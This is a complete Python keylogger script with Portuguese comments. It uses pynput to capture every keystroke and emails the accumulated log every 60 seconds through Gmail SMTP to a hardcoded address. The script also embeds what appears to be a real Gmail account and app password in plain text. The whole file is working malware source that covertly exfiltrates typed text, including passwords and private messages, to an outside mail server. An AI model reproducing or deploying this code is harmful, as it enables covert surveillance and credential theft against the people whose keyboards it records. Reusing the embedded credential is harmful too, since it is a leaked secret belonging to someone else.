from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

# Configuração de E-mail
email_origem = "rainbow20056@gmail.com" # Adicione seu próprio e-mail
email_destino = "rainbow20056@gmail.com"
senha_app_email = "vfbx jwnp ertg arsj" # Adicione sua própria senha de aplicativo pelo 'myaccount.google.com/apppasswords'
# Para adicionar sua própria senha, sua conta Google deve ter a verificação de duas etapas ativada.

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = email_origem
        msg['To'] = email_destino

        try:
            server = smtplib.SMTP("smtp.gmail.com", 587)
            server.starttls()
            server.login(email_origem, senha_app_email)
            server.send_message(msg)
            server.quit()
        except Exception as e:
            print("Erro ao enviar", e)
    
        log = ""

    # Agendar o envio a cada 60 segundos
    Timer(60, enviar_email).start()

def on_press(key):
    global log
    try:
        log += key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log += " "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif key == keyboard.Key.backspace:
            log += "[<]"
        else:
            pass # Ignora control, shift, alt e esc

# Inicia o keylogger e o envio automático

with keyboard.Listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()